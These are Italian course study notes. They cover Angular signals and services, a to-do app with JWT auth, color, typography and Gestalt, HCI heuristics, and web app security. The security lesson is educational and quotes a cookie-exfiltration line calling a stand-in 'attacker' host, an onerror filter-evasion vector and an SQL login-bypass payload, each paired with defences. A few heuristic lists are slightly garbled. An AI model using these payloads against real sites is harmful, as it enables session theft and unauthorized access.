I **signals**, introdotti in Angular 17, tracciano granularmente come e dove lo stato è usato e ottimizzano gli aggiornamenti del rendering. Sono variabili che notificano i consumatori al cambio di valore, per una programmazione reattiva (dichiarativa, asincrona sugli eventi): evitano verifiche di change detection non necessarie e aggiornano solo le parti del DOM che cambiano. Si scrivono con `signal(valore)` più `.set()`/`.update()`; sono read-only con `computed()`. Un **computed signal** è un signal read-only che deriva il suo valore da altri signal, definito con `computed()` più una funzione di derivazione; Angular lo tiene aggiornato automaticamente in modo reattivo, e `set()`/`update()` su un computed danno errore. Un **effect** è una funzione eseguita ogni volta che cambiano dei signal, creata con `effect()`; è eseguita sempre almeno una volta e a ogni esecuzione tiene traccia di ogni signal letto, così al cambio di uno di questi signal l'effect riseegue.

```ts
effect(() => {
  console.log(`Count value changed: ${this.count()}`);
});
```

**Domanda tipica:** «Differenza tra signal, computed ed effect?» Risposta: il signal è stato scrivibile con notifica ai consumatori; il computed è un valore derivato read-only da altri signal, aggiornato automaticamente; l'effect è una funzione con side effect che riseegue ai cambi dei signal letti (almeno una volta); la motivazione è la reattività granulare, così Angular aggiorna solo ciò che cambia.

## Lezione 29 — Angular To-do List

### @Service contro @Injectable

Prima di Angular 22 i servizi si dichiaravano con `@Injectable` (più `providedIn: 'root'` per il provisioning automatico); da Angular 22 `@Injectable` resta supportato e non deprecato, ma i servizi si possono dichiarare con il nuovo decoratore `@Service`, che comunica più esplicitamente il ruolo architetturale. Le proprietà di default di `@Service()` sono: registrazione nel root injector (niente array `providers`), singleton condiviso in tutta l'app, lazy instantiation (l'istanza si crea alla prima richiesta) e tree-shakability (i servizi inutilizzati sono rimossi dal bundle di produzione). `ng generate service` usa `@Service` di default, con l'opzione `--injectable` per autogenerare `@Injectable()`. Le differenze practicali: il root provisioning di default c'è solo con `@Service` (con `@Injectable` serve `providedIn: 'root'`); il singleton al root è di default con `@Service` e va richiesto con `providedIn: 'root'` con `@Injectable`; entrambi supportano `inject()`; la DI via costruttore è ammessa solo da `@Injectable`.

```ts
import { Service } from '@angular/core';
@Service()
export class CalculatorService {
  sum(x: number, y: number): number { return x + y; }
}
```

**Domanda tipica:** «Quali sono le differenze tra @Service e @Injectable?» Risposta: entrambi marcano classi iniettabili e supportano `inject()`; `@Service` registra di default nel root injector come singleton lazy e tree-shakabile, senza `providedIn`; `@Injectable` richiede `providedIn: 'root'` per lo stesso effetto e ammette DI via costruttore; la motivazione è che `@Service` rende esplicito il ruolo architetturale di servizio.

### Struttura dell'app e rotte

L'app To-do List è una SPA moderna su un backend REST esistente, con frontend Angular 22: routing con guard di autenticazione sulle rotte riservate, login con form reattivi e validatori, servizi per lo stato di autenticazione e le chiamate REST, interceptor per il token. Le **rotte** sono path→componente più title; le rotte riservate aggiungono `canActivate: [authGuard]`; sono possibili path parametrici, per esempio `todos/:id` per il dettaglio di un to-do.

```ts
{
  path: "todos",
  component: TodoPageComponent,
  title: "To-do List",
  canActivate: [authGuard]
}
```

L'**AuthGuard** verifica lo stato di autenticazione; se l'utente non è autorizzato mostra un avviso e restituisce un `UrlTree` verso la pagina di login.

```ts
export const authGuard: CanActivateFn = (route, state) => {
  const authService = inject(AuthService);
  if (authService.isUserAuthenticated()) return true;
  return router.parseUrl("/login");
};
```

**Domanda tipica:** «Come proteggi una rotta con un guard di autenticazione?» Risposta: si mette `canActivate: [authGuard]` nella Route; il guard inietta AuthService e controlla `isUserAuthenticated()`; se non autenticato restituisce `router.parseUrl("/login")` (UrlTree, quindi redirect); la motivazione è che restituire UrlTree (non navigate) evita race conditions con più guard.

### Signup, login eAuthService

Il **Signup component** ha un form reattivo associato a un `FormGroup`, con submit tramite `(ngSubmit)` verso `handleSignup`. Gli errori di validazione sono leggibili dallo stato del form (per esempio `signupForm.controls.pass.errors`) con messaggi mirati per validator (`required`, `minlength`, `maxlength` sulla password). Il flag `submitted` serve perché senza di esso gli errori si vedrebbero appena caricata la pagina, prima ancora di aver compilato i campi. I toast si mostrano con ToastrService dalla logica del componente (per esempio il gestore del submit), non dal template, perché il contenitore dei toast è esterno al Router; mostrarli lontano dal campo non è ottima pratica, perché l'utente deve rimappare l'errore a ritroso.

**Domanda tipica:** «Come si gestisce la validazione in un form di signup reattivo?» Risposta: il form reattivo è associato a un `FormGroup` e il submit è `(ngSubmit)` verso `handleSignup`; gli errori sono leggibili dallo stato del form (per esempio `signupForm.controls.pass.errors`) con messaggi mirati per validator (`required`, `minlength`, `maxlength`); il flag `submitted` li evita prima che l'utente compili i campi; la motivazione è il feedback mirato, e i toast si mostrano dalla logica (ToastrService) perché il contenitore è esterno al Router.

Il **Login component** ha un form reattivo con validatori: `Validators.required` su username e password, `Validators.minLength(4)` e `Validators.maxLength(16)` sulla password. Il metodo di login controlla la validità e chiama il servizio REST iscrivendosi all'Observable: `next` aggiorna il token nell'AuthService, `error` segnala credenziali non valide, `complete` dà il benvenuto e naviga alla lista dei to-do. Il template mostra gli errori solo quando servono, con `@if` sugli errori `required`/`minlength` del controllo password.

L'**AuthService** tiene lo stato di autenticazione in uno signal scrivibile (user, token, flag isAuthenticated), con valori iniziali da `localStorage` verificati sulla scadenza del token. Espone user/token/isAuthenticated come computed signal che derivano dallo stato, con aggiornamento automatico reattivo. Avvertenza importante: `verifyToken` controlla solo la scadenza, perché la firma non si verifica lato frontend (il secret finirebbe nel bundle e chiunque potrebbe falsificare le richieste), quindi la verifica della firma è del backend. `updateToken` riceve la stringa JWT dal backend, la decodifica con libreria apposita, legge il payload ed estrae il nome utente; aggiorna lo stato (user, token, esito di verifyToken) e la propagazione reattiva aggiorna computed ed effect. Un effect nel costruttore del servizio tiene allineati i dati con `localStorage` (salva token e user se non null, altrimenti li rimuove). Sulla revoca dei token: un backend non può invalidare un singolo token con firma valida senza cambiare il secret (che invaliderebbe tutti), quindi serve un elenco di token revocati, che rende il backend non più stateless (lista condivisa tra le copie).

**Domanda tipica:** «Come gestisci lo stato di autenticazione in Angular?» Risposta: uno signal scrivibile con user/token/isAuthenticated, inizializzato da localStorage; computed signal derivati per esporre i valori in modo reattivo; un effect che sincronizza localStorage ad ogni cambio; il limite è che lato client si verifica solo la scadenza, non la firma (il segreto sarebbe nel bundle).

Il **Logout component** non ha template proprio perché fa sempre un redirect: in `ngOnInit` controlla se l'utente è autenticato; se no, mostra un avviso e rimanda alla home; altrimenti invoca `logout()` dell'AuthService e fa redirect. `logout()` azzera lo stato impostando i campi del signal a null, quindi i computed si aggiornano da soli e l'effect svuota localStorage, senza aggiornare nulla a mano.

Il **RestBackendService** incapsula le chiamate HTTP verso il backend (per esempio il POST di login all'endpoint di autenticazione) con `HttpClient` iniettato nel costruttore e opzioni con header `Content-Type: application/json`, applicate uniformemente a tutte le richieste in uscita. La richiesta POST è parametrica rispetto al tipo di risposta e restituisce direttamente l'Observable di `http.post`, gestibile con `subscribe`.

L'**auth interceptor** aggiunge a ogni richiesta in uscita l'header di autorizzazione con il token: clona la richiesta con `request.clone()` impostando `Authorization` con prefisso `Bearer`, poi prosegue con `next(request)` verso gli eventuali interceptor successivi.

**Domanda tipica:** «Come aggiunge un interceptor il token di autenticazione alle richieste?» Risposta: clona la richiesta con `request.clone()` impostando l'header `Authorization` con prefisso `Bearer`; prosegue con `next(request)` verso gli eventuali interceptor successivi; è registrato via `withInterceptors` in `provideHttpClient`; la motivazione è applicare una logica trasversale uniformemente a tutte le richieste in uscita.

### I componenti della pagina To-do

I **componenti della pagina To-do** comprendono un form reattivo per creare nuovi elementi, il fetch della lista all'inizializzazione, la creazione e la cancellazione. Ogni to-do è un componente separato `<app-todo-item>` che riceve l'elemento come proprietà e può emettere eventi di cancellazione. La lista itera con `@for` usando `track item.id` e `@empty` per la lista vuota. `TodoItemComponent` dichiara l'input `todoItem` con `@Input({ required: true })` e l'output `delete` con `@Output()` ed `EventEmitter`.

**Domanda tipica:** «Come sono fatti i componenti di comunicazione nella to-do list?» Risposta: il padre passa il to-do al figlio con input obbligatorio `@Input({required:true})`; il figlio emette la cancellazione con `@Output()` più `EventEmitter`; la lista usa `@for ... track item.id` più `@empty`; la motivazione è l'identità stabile degli elementi e la comunicazione unidirezionale con eventi verso l'alto.

# S6 — Lezioni 30–33 (forma narrativa)

## Lezione 30 — Color, Typography and Gestalt

### Colore

Questa lezione parte dalla fisiologia: prima di capire come si progetta con il colore, bisogna capire come l'occhio lo riceve.

1. **Rods e coni.** La retina possiede due tipi di fotorecettori. I bastoncelli (rods) registrano solo bianco e nero, sono molto sensibili alla luce e si concentrano nella periferia: sono loro a permetterci la vision notturna e periferica. I coni, invece, registrano il colore e hanno densità massima nella fovea, la zona centrale della retina. La conseguenza pratica è importante: poiché la densità dei coni è massima al centro, dove l'occhio guarda direttamente, per vedere dettagli e colore bisogna guardare direttamente l'oggetto; nella periferia si vedono soprattutto movimento e luminanza.

   **Domanda tipica:** «Spiega la differenza tra rod e cone e la loro distribuzione sulla retina» → I rod sono i fotorecettori bianco/nero, molto sensibili alla luce, concentrati nella periferia e responsabili della vision notturna; i coni registrano il colore (sistema tricromatico) e sono concentrati nella fovea, dove servono per dettaglio e colore. Da qui la conseguenza: l'occhio "vede" bene colore e dettaglio solo dove guarda direttamente. È la base fisiologica di tutta la percezione del colore nel corso.

2. **Tipi di coni.** Esistono tre tipi di coni, sensibili a lunghezze d'onda diverse (rosso, verde, blu). Ogni cono registra una sola lunghezza d'onda e il cervello combina i segnali dei tre tipi per costruire la sensazione di colore. Il blu è il più difficile da rilevare, perché i coni sensibili al blu sono i meno numerosi: servono più fotorecettori per distinguere lunghezze d'onda vicine, quindi tonalità di blu simili sono meno distinguibili, e la difficoltà peggiora con l'età.

   **Domanda tipica:** «Perché il blu è il colore più difficile da percepire?» → Perché i coni sensibili al blu sono i meno numerous sulla retina; per distinguere lunghezze d'onda vicine servono più fotorecettori, quindi tonalità di blu simili sono meno distinguibili, soprattutto con l'età. Questo spiega i limiti della palette e la scelta dei colori nell'interfaccia.

3. **Rilevamento forme e bordi.** Il sistema visivo rileva prima le forme e i bordi ad alto contrasto. I bordi blu sono i più faticosi da rilevare (coerente con il fatto che i coni blu sono pochi), mentre i colori saturi emergono meglio su sfondi neutri. L'applicazione al design è diretta: gli elementi d'interfaccia critici vanno messi ad alto contrasto e con buona saturazione.

   **Domanda tipica:** «Come fa il sistema visivo a rilevare forme e bordi?» → Il sistema privilegia gli stimoli ad alto contrasto; i bordi blu sono i più faticosi (pochi coni blu), quelli saturi su sfondo neutro emergono prima. Applicazione: elementi critici ad alto contrasto. Collega fisiologia e design.

4. **CMYK sottrattivo vs RGB additivo.** Esistono due modelli colore in base al dispositivo. Il modello CMYK (ciano, magenta, giallo, key/black) è quello della stampa: la sovrapposizione degli inchiostri sottrae luce (CMY+A=B). Il modello RGB (rosso, verde, blu) è quello dello schermo: la sovrapposizione della luce aggiunge (R+G+B=bianco). Sullo schermo entra in gioco anche il subpixel: ogni pixel è formato da subpixel rosso, verde e blu attivati separatamente, e il cervello li combina nel colore percepito.

   **Domanda tipica:** «Confronta modelli additivo e sottrattivo» → Il modello additivo RGB è per gli schermi (la luce si somma, tutti e tre al massimo danno il bianco); quello sottrattivo CMYK è per la stampa (gli inchiostri tolgono luce, tutti insieme danno un nero teorico, per questo esiste il nero K). È la differenza fisica tra i dispositivi di output.

5. **HSL.** Per progettare i colori in modo sistematico si usa il modello HSL: Hue è il tipo di colore espresso su una ruota di 0–360°, Saturation è l'intensità (0–100%, dove 0% è grigio), Lightness è la chiarità (0–100%). Da un colore base si derivano tre varianti: il tint è il colore con bianco aggiunto (più chiaro), lo shade è il colore con nero aggiunto (più scuro), il tone è il colore con grigio aggiunto.

   **Domanda tipica:** «Definisci HSL e tint/shade/tone» → H è il tono su 0-360, S la saturazione, L la luminanza; tint = colore + bianco, shade = colore + nero, tone = colore + grigio. Serve a generare palette coerenti partendo da un colore base: è lo strumento pratico di progettazione delle palette.

6. **Palette: massimo sei colori, regola 60-30-10.** Una palette non deve superare i sei colori, e va strutturata con la regola 60-30-10: il 60% è il colore dominante (sfondo, neutri), il 30% il colore secondario (superfici), il 10% il colore d'accento riservato all'azione primaria. Troppi colori producono rumore visivo.

   **Domanda tipica:** «Come si struttura una palette?» → Pochi colori (al massimo sei) con gerarchia 60-30-10; l'accento è riservato al solo elemento d'azione. Si applica direttamente al design di un'interfaccia.

7. **Armonie cromatiche.** Le armonie sono schemi di scelta dei colori sulla ruota: l'armonia monocromatica usa un solo colore con variazioni di saturazione e luminanza; quella analoga usa colori adiacenti sulla ruota (entro circa 30–60°); quella complementare usa i colori opposti (180°, massimo contrasto); le complementari divise usano il complementare di un colore più i due colori vicini al complementare; la triadica usa tre colori distanti 120° l'uno dall'altro.

   **Domanda tipica:** «Descrivi le armonie e quando usarle» → La monocromatica dà coerenza; l'analoga dà armonia morbida; la complementare dà contrasto/accento; la divisa dà contrasto più morbido; la triadica è vivace ma equilibrata. Si scelgono in base al caso concreto.

8. **Psicologia del colore.** Il colore trasmette un significato culturale e appreso, non innato: in Cina il rosso significa fortuna e festeggiamenti, negli USA il verde significa denaro, il verde evoca la terra e la natura, il rosso significa pericolo ed errore, il blu significa fiducia. Il punto chiave è che il significato non è universale: dipende dalla cultura dell'utente.

   **Domanda tipica:** «Il significato del colore è universale?» → No, è appreso e culturale: lo stesso colore cambia segno in culture diverse (rosso Cina contro rosso errore in occidente). Da qui la necessità di localizzare l'interfaccia.

9. **Serif vs sans-serif.** Un font serif ha un tratto finale, il "piedistallo", sulle estremità delle lettere: è legato alla scrittura a mano e a penna, e richiede più spazio. Il sans-serif non ha tratti terminali, ha forme pulite ed è più leggibile su schermo a basse risoluzioni. Esempi: serif = Times New Roman, Garamond; sans-serif = Helvetica, Arial, Verdana.

   **Domanda tipica:** «Differenza serif/sans-serif e dove usarle» → Il serif ha i piedistalli, è tradizionalmente elegante ma meno leggibile su schermo; il sans-serif è pulito e leggibile su schermo, quindi è il default per le interfacce. È la distinzione classica d'esame.

10. **L'ipotesi del serif.** L'ipotesi del serif sostiene che i piedistalli guidino l'occhio lungo la riga, migliorando la leggibilità, e che la forma della lettera sia storicamente provata. Però, per lo schermo, la letteratura è mista: a basse risoluzioni vince il sans-serif. Va quindi citata come ipotesi controversa, non come fatto acquisito.

    **Domanda tipica:** «Che cos'è l'ipotesi del serif?» → I piedistalli guidano l'occhio lungo la riga migliorando la leggibilità; però su schermo a basse risoluzioni il sans-serif vince, quindi va presentata come ipotesi controversa, non come fatto. Distingue opinione teoretica da evidenza.

11. **Tipografia per UI.** Le interfacce richiedono leggibilità a distanza variabile e su pixel: si scelgono font senza seriffature strette, con dimensioni del corpo ≥16px e interlinea circa 1.5, ed si evitano i font decorativi. Quanto alla dislessia, alcuni font sono più leggibili per i dislessici; in opposizione, font come Papyrus, Chiller e ONYX sono citati come esempi di font da evitare, perché decorativi e a bassa leggibilità.

    **Domanda tipica:** «Che font eviti in un'interfaccia e perché?» → I decorativi (Papyrus, Chiller, ONYX) perché le forme irregolari riducono leggibilità e velocità di lettura; si preferiscono sans-serif pulite. Applica il criterio di leggibilità.

12. **Word Superiority Effect e maiuscolo.** Grazie al Word Superiority Effect, le parole sono riconosciute più in fretta delle lettere isolate, perché il contesto aiuta. Il maiuscolo, con tutte le lettere della stessa altezza, rende più lenta la lettura: la forma globale della parola, che è il cue che aiuta il riconoscimento, si perde. Il maiuscolo è quindi adatto solo a poche lettere o etichette molto brevi; la regola è: maiuscolo solo per acronimi o etichette molto brevi.

    **Domanda tipica:** «Perché il maiuscolo è difficile da leggere?» → Tutte le lettere hanno la stessa altezza, quindi la forma globale della parola (cue del Word Superiority Effect) sparisce e la lettura rallenta; si usa solo per poche lettere. È la regola operativa sull'uso del maiuscolo.

13. **Combinazione caratteri.** Quando si combinano caratteri diversi ci sono tre regimi: concordante, con la stessa famiglia e peso diverso, che dà unità; conflittuale, con famiglie simili ma diverse, che dà tensione; contrastante, con famiglie molto diverse, che dà una gerarchia forte. La regola è: massimo due famiglie in un'interfaccia.

    **Domanda tipica:** «Come si combinano caratteri diversi in un'interfaccia?» → Tre regimi: concordante (stessa famiglia, peso diverso: unità), conflittuale (famiglie simili: tensione), contrastante (molto diverse: gerarchia forte); massimo due famiglie. È la regola operativa di layout tipografico.

14. **Gerarchie tipografiche.** Dimensione, peso e colore stabiliscono la gerarchia tipografica; la dimensione è il cue più forte. Da citare quando si spiega il layout di una pagina.

### Gestalt

15. **I principi Gestalt.** I principi Gestalt descrivono come il sistema visivo organizza gli stimoli in figure e gruppi. Sono euristiche percettive, non leggi universali: descrivono tendenze, non garanzie. I principi sono: similarità, prossimità, connessione, regione comune, sorte comune, figura/sfondo, simmetria, continuità.

    **Domanda tipica:** «I principi Gestalt sono leggi?» → No, sono euristiche descrittive della percezione: spiegano le tendenze di raggruppamento ma non valgono sempre in modo automatico. Distingue descrizione da prescrizione.

16. **Similarità.** Elementi simili per colore, forma o dimensione appaiono raggruppati. A parità di cue, il colore prevale su forma e dimensione.

    **Domanda tipica:** «Cosa succede quando similarità e altri cue contraddicono?» → Elementi simili per colore/forma/dimensione appaiono raggruppati; a parità di cue il colore prevale. È la gerarchia dei cue di raggruppamento.

17. **Prossimità.** Elementi vicini appaiono raggruppati, e il whitespace è lo strumento principale. Le applicazioni sono concrete: in un form, etichetta e campo stanno vicini; le etichette vanno sopra o a sinistra del campo, non lontane; la spaziatura tra gruppi deve essere maggiore di quella intra-gruppo.

    **Domanda tipica:** «Come usi la prossimità in un form?» → Etichetta vicina al proprio campo, gruppi separati da più spazio; così ogni coppia etichetta-campo è percepita come unità. È l'applicazione diretta al layout.

18. **Connettività.** Elementi collegati da linee sono percepiti come gruppo. La connessità prevale su prossimità e similarità: una linea vince sullo spazio e sul colore. Le applicazioni sono le linee guida in form e tabelle e i connettori in diagrammi.

    **Domanda tipica:** «Che cos'è la connettività e quando prevale?» → Elementi collegati da linee sono percepiti come gruppo; la connessità prevale su prossimità e similarità (una linea vince su spazio e colore). Applicazioni: linee guida in form, connettori in diagrammi. È la gerarchia dei cue.

19. **Regione comune.** Elementi dentro un'area chiusa (contorno o sfondo comune) sono percepiti come gruppo, anche se distanti tra loro; la regione comune prevale sulla sola prossimità. Le applicazioni sono card, pannelli e box.

    **Domanda tipica:** «Che cos'è la regione comune?» → Elementi dentro un'area chiusa (contorno/sfondo comune) sono percepiti come gruppo anche se distanti; prevale sulla sola prossimità. Applicazione: card, pannelli, box. È un cue di raggruppamento forte.

20. **Gerarchia visiva.** Il disegno guida l'occhio: in occidente la lettura segue l'F (in alto a sinistra, poi le righe) e il pattern a Z; scala e contrasto stabiliscono l'ordine di lettura. Da citare quando si spiega il layout di una pagina.
## Lezione 31 — Guidelines and Principles in HCI

### Linee guida e regole

1. **Linee guida.** Le linee guida sono regole di progetto generali. Hanno però dei limiti: non coprono tutti i domini e vanno adattate al contesto. Gli insiemi noti di linee guida sono: Microsoft Windows, Apple HIG, IBM CUA, W3C/WCAG.

2. **Le 8 regole di Shneiderman.** Le otto regole sono: (1) mira alla coerenza; (2) consenti abbreviazioni per esperti; (3) info di feedback; (4) chiusura dei dialoghi; (5) prevenzione degli errori; (6) permessi di annullamento (undo); (7) allow reversal of actions; (8) allow central locus of control. In sintesi: coerenza, abbreviazioni, feedback, chiusura, prevenzione errori, undo, controllo centrale.

   **Domanda tipica:** «Elenca le regole di Shneiderman» → Le otto sopra, con una frase ciascuna; per esempio "prevenzione errori: conferma prima di azioni distruttive". È un elenco da ricordare integralmente.

3. **Le 10 euristiche di Nielsen-Molich.** Le dieci euristiche sono: visibilità dello stato del sistema; corrispondenza tra sistema e mondo reale; libertà e controllo dell'utente; coerenza ed errori; riconoscimento piuttosto che ricordo; flessibilità ed efficienza; estetica e design minimalista; aiuto agli utenti nel riconoscere e diagnosticare errori; prevenzione degli errori; help e documentazione. Le fanno corollario il principio "less is more" e la legge di Hick (più opzioni → più tempo di decisione), e le mappature naturali tra controllo ed effetto.

   **Domanda tipica:** «Elenca le 10 euristiche» → Le dieci sopra, con una spiegazione breve; citare less-is-more e Hick come corollari. È un elenco da memoria.

4. **Lingua utente.** L'interfaccia parla la lingua dell'utente: termini del dominio, non gergo tecnico. La localizzazione significa adattare non solo la lingua ma anche unità, formato date e convenzioni culturali.

5. **Recognition over recall.** È meglio far riconoscere che ricordare: menù, opzioni visibili, suggerimenti; l'utente non deve ricordarsi codice o comandi. Gli esempi sono autocomplete, icone con etichetta, cronologia.

   **Domanda tipica:** «Riconoscimento vs ricordo con esempio» → Il riconoscimento sono le opzioni visibili (menù, autocomplete); il ricordo è dover ricordare la sequenza (codice, comandi); l'interfaccia deve preferire il riconoscimento perché la memoria di lavoro è limitata. È l'euristica centrale.

6. **Coerenza.** La coerenza ha tre livelli: coerenza interna (stesso prodotto: stessi termini, stesse icone per la stessa funzione); coerenza delle informazioni (stessi dati mostrati allo stesso modo); coerenza esterna (stessa piattaforma o concorrenti: convenzioni note). La coerenza riduce il carico di apprendimento.

   **Domanda tipica:** «Che tipi di coerenza?» → Interna (dentro il prodotto), informazioni (stessi dati stessa rappresentazione), esterna (convenzioni di piattaforma/settore); riduce apprendimento ed errori. È la tripartizione da citare.

7. **Feedback.** Ogni azione produce un esito visibile entro tempi accettabili. Il feedback non sono solo messaggi di errore: comprendono anche progresso (barre di caricamento), conferme, stato. Deve persistere quando serve (per esempio un indicatore di salvataggio) e non deve essere astratto: dire "salvato", non "operazione completata con codice 200".

   **Domanda tipica:** «Cos'è il feedback e quando serve?» → È l'esito visibile di ogni azione; serve sempre, non solo sugli errori; deve essere specifico e persistente se l'azione ha effetti a lungo termine. È la regola operativa.

8. **Tempi di risposta.** I tempi si leggono come una scala: sotto 0,1s il sistema sembra rispondere per istinto; sotto 1s il flusso di pensiero continua, con lieve perdita di continuità se interrotto; intorno a 10s l'attenzione è concentrata e servono indicatori di attività; sopra 10s l'utente perde l'attenzione, quindi servono feedback di progresso e la possibilità di abbandonare.

   **Domanda tipica:** «Tempi di risposta e il loro effetto» → Le quattro soglie sopra con l'effetto percettivo; guida quando serve un indicatore di caricamento.

9. **Labor Perception Bias.** Gli utenti sovrastimano il tempo che le loro azioni richiedono e il lavoro che svolgono: tendono a pensare che tutto sia più veloce o più lento di quanto sia. La conseguenza di design è che non ci si può basare sull'autostima dell'utente per i tempi: bisogna mostrare il progresso reale.

   **Domanda tipica:** «Cos'è il Labor Perception Bias?» → Gli utenti sovrastimano il tempo/lavoro delle proprie azioni; quindi non calibrare i tempi sull'autostima dell'utente ma mostrare progresso reale. Giustifica gli indicatori di attività.

10. **Uscite chiare.** Ogni azione deve avere un esito chiaro (riuscita o fallita). L'undo deve essere possibile per massimo circa 10 secondi, finché l'utente non si è allontanato dall'azione; le azioni distruttive o irreversibili richiedono conferma.

11. **Scorciatoie.** Per gli utenti esperti si prevedono abbreviazioni, hotkey e gesture. Devono essere opzionali (non ostacolano i principianti) e discoverable (documentate).

12. **Messaggi di errore.** Le quattro regole di Shneiderman sono: (1) in linguaggio comune, non codice; (2) indicare il problema con precisione; (3) proporre una soluzione; (4) in modo negativo ma non offensivo. I termini offensivi da evitare sono "invalid input", "illegal", "wrong". I livelli sono: errore inline sul campo, banner, modale per errori gravi.

    **Domanda tipica:** «Come si progetta un messaggio di errore?» → Linguaggio comune, problema specifico, soluzione proposta, tono non offensivo; esempio: "Il campo email manca la chiocciola — aggiungi @dominio". Le quattro regole sono citate testualmente.

13. **Prevenzione errori.** Meglio prevenire che correggere: default sensati, vincoli sul campo (massimo, formato), conferma prima di azioni distruttive, disabilitare azioni non disponibili, suggerimenti contestuali. La distinzione centrale è tra slip e mistake.

    **Domanda tipica:** «Slip o mistake? Come si prevengono?» → Slip è errore di esecuzione con modello mentale corretto (click sbagliato, capture error: il sistema fa qualcosa che non volevi perché il comportamento è automatico); mistake è modello mentale errato (uso sbagliato della funzione). La prevenzione è con default, vincoli, conferma, undo. È la distinzione richiesta d'esame.

14. **Manuali e aiuto.** Vale il principio «gli utenti non leggono i manuali»: l'aiuto deve essere contestuale (help nel punto d'uso), cercando le parole dell'utente, non del sistema.

15. **Usabilità universale.** Il design deve funzionare per il maggior numero possibile di utenti. Vale il curb cut effect: la rampa per le carrozzine migliora l'uso per tutti (passeggini, valigie). Il principio è che le soluzioni per i casi extremi migliorano l'esperienza media.

16. **Dialoghi con chiusura.** Ogni dialogo si chiude con un esito esplicito (OK/annulla) e un ritorno al contesto. L'esempio è l'e-commerce: dopo l'acquisto, conferma più riepilogo più azione successiva (tracciamento), non un vicolo cieco.

## Lezione 32 — Web App Security

### Fondamenti

1. **Sicurezza = triade.** La sicurezza web si definisce con la triade: confidentiality (nessuno non autorizzato legge), integrity (nessuno non autorizzato modifica), availability (il servizio risponde a chi deve). Gli attacchi si collocano su due livelli: network (sniffing, MITM) e application (input non fidato: XSS, CSRF, SQLi).

   **Domanda tipica:** «Definisci sicurezza web e i suoi livelli» → Triade C/I/A più attacco a livello di rete contro livello applicativo (dove agiscono XSS/CSRF/SQLi). È la definizione base di tutta la lezione.

2. **Catena stack / anello più debole.** La sicurezza è alta quanto il livello più debole: browser, server, DB, dipendenze, deploy. Da qui l'igiene: monitorare le advisory (CVE), mantenere le librerie (non abbandonate), aggiornare regolarmente, e applicare il least privilege (ogni componente con il minimo permesso necessario).

   **Domanda tipica:** «Perché basta un anello debole?» → Un attaccante sceglie il punto più debole (per esempio una libreria non aggiornata) anche se il resto è solido; da qui l'igiene: advisory, librerie mantenute, patch, least privilege. Giustifica la manutenzione.

3. **OWASP.** OWASP è l'organizzazione di riferimento; il suo Top 10 elenca le vulnerabilità web più diffuse (injection, broken auth, XSS e altre). Si cita come standard di riferimento per classificare gli attacchi.

4. **XSS (Cross-Site Scripting).** Lo XSS è l'iniezione di codice client-side eseguito nel browser della vittima. Le conseguenze sono: furto di cookie e sessione, lettura o modifica di localStorage, manipolazione della pagina, cattura di eventi (keylogger in JS). I filtri naïve si aggirano con maiuscole, attributi ed event handler (per esempio `<img onerror=...>`): è la filter evasion. L'esfiltrazione è l'invio dei dati rubati a un server esterno, per esempio con `fetch('https://attacker/'+document.cookie)`.

   **Domanda tipica:** «Cosa può fare un XSS e come si evade un filtro?» → Ruba cookie/localStorage, manipola la pagina, ascolta eventi; l'evasione usa varianti sintattiche (case, handler, encoding); l'esfiltrazione va verso un dominio esterno. È l'attacco centrale del programma.

5. **Escaping e sanitizzazione.** La difesa è rendere inoffensivo il contenuto. L'escaping converte i caratteri speciali in entità (`<` diventa `&lt;`, quindi `<script>` diventa testo visibile, non eseguibile). La sanitizzazione ripulisce il markup, allowing solo tag e attributi sicuri (per esempio la libreria `sanitize` su Node, o DOMPurify). La regola è che l'escaping dipende dal contesto: HTML, attribute, JS e URL sono contesti diversi.

   **Domanda tipica:** «Escaping vs sanitizzazione?» → L'escaping codifica i caratteri speciali (`&lt;script&gt;`) così il browser mostra testo; la sanitizzazione rimuove o normalizza le parti insicure del markup; si applica per contesto. Sono le due difese distinte.

6. **Angular: sanitizzazione automatica.** Angular escapa automaticamente i binding `{{ }}` e le proprietà, quindi il XSS da interpolazione è già coperto. Per HTML volutamente "fidato" si usa `DomSanitizer.bypassSecurityTrustHtml(html)`, che salta la sanitizzazione: va usato solo su contenuto fidato, mai su input utente.

   **Domanda tipica:** «Angular è immune a XSS?» → No: i binding sono escapati di default, ma con bypassSecurityTrustHtml (o innerHTML con contenuto utente non ripulito) la vulnerabilità si riapre; la regola è non bypassare mai input non fidato. È la trappola classica d'esame.

7. **CSRF (Cross-Site Request Forgery).** Il browser allega automaticamente i cookie del sito a ogni richiesta verso quel dominio, anche se la richiesta parte da un altro sito. L'attaccante così fa partire una richiesta autenticata a nome dell'utente (per esempio un bonifico). Il diagramma è:

   ```mermaid
sequenceDiagram
  participant V as Vittima (browser)
  participant A as Sito malevolo
  participant B as Web app legittima (banca)
  V->>B: login (riceve il cookie sid)
  V->>A: click sul link malevolo
  A->>B: POST /transfer nascosto verso il sito legittimo
  B->>V: il browser allega il cookie sid alla richiesta
  Note over V,B: la richiesta porta il cookie valido:\nla banca esegue il trasferimento
```

   **Domanda tipica:** «Perché CSRF funziona?» → Perché i cookie viaggiano automaticamente con ogni richiesta verso il dominio, quindi il server non distingue richiesta voluta da iniettata; il form POST nascosto è il vettore tipico. È il meccanismo alla base.

8. **Synchronizer token pattern.** Il server genera un token imprevedibile per sessione o per form e lo esige in ogni richiesta mutante. Il token viaggia nel corpo o negli header, non nei cookie, quindi l'attaccante non può conoscerlo. Le condizioni di sicurezza sono due: non deve esserci XSS (altrimenti il token viene rubato) e il token deve essere non predicibile. La libreria Node è `tiny-csrf`.

   **Domanda tipica:** «Come funziona il token synchronizer?» → Token segreto per sessione richiesto a ogni POST; funziona solo se non c'è XSS e il token è imprevedibile; esempio tiny-csrf. È la difesa standard citata a lezione.

9. **SQL injection.** L'SQL injection nasce da input utente concatenato nella query, che ne cambia la semantica. L'esempio degli appunti è il login con username `luigi@webtech-sh.op' --` e qualunque password: la `'` chiude la stringa e `--` commenta il resto della query, rimuovendo il controllo della password. La query diventa:

   ```sql
SELECT * FROM Users
WHERE email = 'luigi@webtech-sh.op' --' AND password = '...' AND deletedAt IS NULL
```

   Le difese sono i prepared statements con parametri, in cui il valore è legato con il bind e il DB lo tratta come dato, mai come codice:

   ```js
models.sequelize.query(
  'SELECT * FROM Users WHERE email = $1 AND password = $2',
  { bind: [ req.body.email, security.hash(req.body.password) ] }
);
```

   Completano la difesa i query builder e gli ORM (per esempio Sequelize) e le allowlist per gli ordinamenti dinamici.

